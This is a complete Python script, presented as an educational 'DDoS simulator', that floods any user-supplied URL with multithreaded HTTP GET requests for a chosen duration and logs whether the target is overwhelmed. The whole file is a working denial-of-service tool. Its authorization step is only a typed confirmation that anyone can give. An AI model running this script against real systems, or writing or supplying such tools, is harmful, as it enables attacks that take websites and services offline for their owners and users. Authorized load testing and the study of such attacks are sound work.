#!/usr/bin/env python3
"""
DDoS Simulation Module
ADMIN ONLY - Educational stress testing for authorized environments
"""
import requests
import threading
import time
import sys
import os
import json
from datetime import datetime

def ddos_attack(target_url, duration, num_threads=100):
    """
    Simulates a Distributed Denial of Service attack.
    EDUCATIONAL PURPOSE ONLY - Use only on authorized test systems.

    Args:
        target_url: Target URL to test
        duration: Duration in seconds
        num_threads: Number of concurrent threads (default: 100)
    """
    end_time = time.time() + duration
    request_count = 0
    success_count = 0
    error_count = 0
    lock = threading.Lock()

    print("[!] ========================================")
    print("[!] DDoS SIMULATION MODULE")
    print("[!] EDUCATIONAL USE ONLY")
    print("[!] ========================================")
    print()
    print(f"[+] Target: {target_url}")
    print(f"[+] Duration: {duration} seconds")
    print(f"[+] Concurrent threads: {num_threads}")
    print()
    print("[+] Starting DDoS simulation...")
    print()

    def send_request():
        nonlocal request_count, success_count, error_count

        while time.time() < end_time:
            try:
                response = requests.get(target_url, timeout=5)
                with lock:
                    request_count += 1
                    if response.status_code == 200:
                        success_count += 1
                    if request_count % 100 == 0:
                        print(f"[+] Sent {request_count} requests - Status: {response.status_code}")
            except requests.exceptions.Timeout:
                with lock:
                    error_count += 1
                    request_count += 1
            except requests.exceptions.ConnectionError:
                with lock:
                    error_count += 1
                    request_count += 1
                    print(f"[!] Connection error - Target may be overwhelmed or unreachable")
            except Exception as e:
                with lock:
                    error_count += 1
                    request_count += 1

    # Create and start threads
    threads = []
    start_time = time.time()

    print(f"[+] Launching {num_threads} concurrent threads...")
    for i in range(num_threads):
        thread = threading.Thread(target=send_request)
        threads.append(thread)
        thread.start()

    # Wait for all threads to complete
    for thread in threads:
        thread.join()

    actual_duration = time.time() - start_time

    # Calculate statistics
    requests_per_second = request_count / actual_duration if actual_duration > 0 else 0
    success_rate = (success_count / request_count * 100) if request_count > 0 else 0

    results = {
        "target_url": target_url,
        "duration": actual_duration,
        "num_threads": num_threads,
        "total_requests": request_count,
        "successful_requests": success_count,
        "failed_requests": error_count,
        "requests_per_second": requests_per_second,
        "success_rate": success_rate,
        "timestamp": datetime.now().isoformat()
    }

    print()
    print("[+] DDoS simulation completed")
    print(f"[+] Results:")
    print(f"    Total requests: {request_count}")
    print(f"    Successful: {success_count}")
    print(f"    Failed: {error_count}")
    print(f"    Duration: {actual_duration:.2f} seconds")
    print(f"    Requests/second: {requests_per_second:.2f}")
    print(f"    Success rate: {success_rate:.2f}%")
    print()

    save_results(results)
    return results

def save_results(results):
    """Save DDoS simulation results to log file"""
    log_dir = "./logs"
    os.makedirs(log_dir, exist_ok=True)

    # Save JSON version
    json_file = f"{log_dir}/ddos_results.json"
    with open(json_file, "w") as jf:
        json.dump(results, jf, indent=2)

    # Save text log
    log_file = f"{log_dir}/ddos_simulation_results.log"
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")

    with open(log_file, "a") as f:
        f.write(f"\n{'='*70}\n")
        f.write(f"DDoS SIMULATION RESULTS\n")
        f.write(f"Timestamp: {timestamp}\n")
        f.write(f"{'='*70}\n\n")
        f.write(f"Target URL: {results['target_url']}\n")
        f.write(f"Duration: {results['duration']:.2f} seconds\n")
        f.write(f"Concurrent threads: {results['num_threads']}\n")
        f.write(f"Total requests: {results['total_requests']}\n")
        f.write(f"Successful requests: {results['successful_requests']}\n")
        f.write(f"Failed requests: {results['failed_requests']}\n")
        f.write(f"Requests per second: {results['requests_per_second']:.2f}\n")
        f.write(f"Success rate: {results['success_rate']:.2f}%\n")
        f.write(f"\n{'='*70}\n\n")

    print(f"[+] Results saved to {log_file}")

def main():
    print()
    print("[!] ========================================")
    print("[!] CyberSecToolKit - DDoS Simulator")
    print("[!] EDUCATIONAL USE ONLY")
    print("[!] ========================================")
    print()
    print("[!] WARNING: Only use on authorized test systems!")
    print("[!] Unauthorized testing is illegal!")
    print()

    if len(sys.argv) >= 2:
        target_url = sys.argv[1]
        duration = int(sys.argv[2]) if len(sys.argv) > 2 else 60
        num_threads = int(sys.argv[3]) if len(sys.argv) > 3 else 100
    else:
        target_url = input("Enter the target URL: ")
        duration = int(input("Enter duration in seconds (default 60): ") or "60")
        num_threads = int(input("Enter number of concurrent threads (default 100): ") or "100")

    if not target_url:
        print("[-] No target URL provided")
        sys.exit(1)

    # Confirm target is authorized
    print(f"\n[?] Confirm testing against: {target_url}")
    print(f"[?] Duration: {duration}s, Threads: {num_threads}")
    confirm = input("[?] Type 'AUTHORIZED' to continue: ")

    if confirm != "AUTHORIZED":
        print("[-] Test cancelled")
        sys.exit(1)

    ddos_attack(target_url, duration, num_threads)

if __name__ == "__main__":
    main()
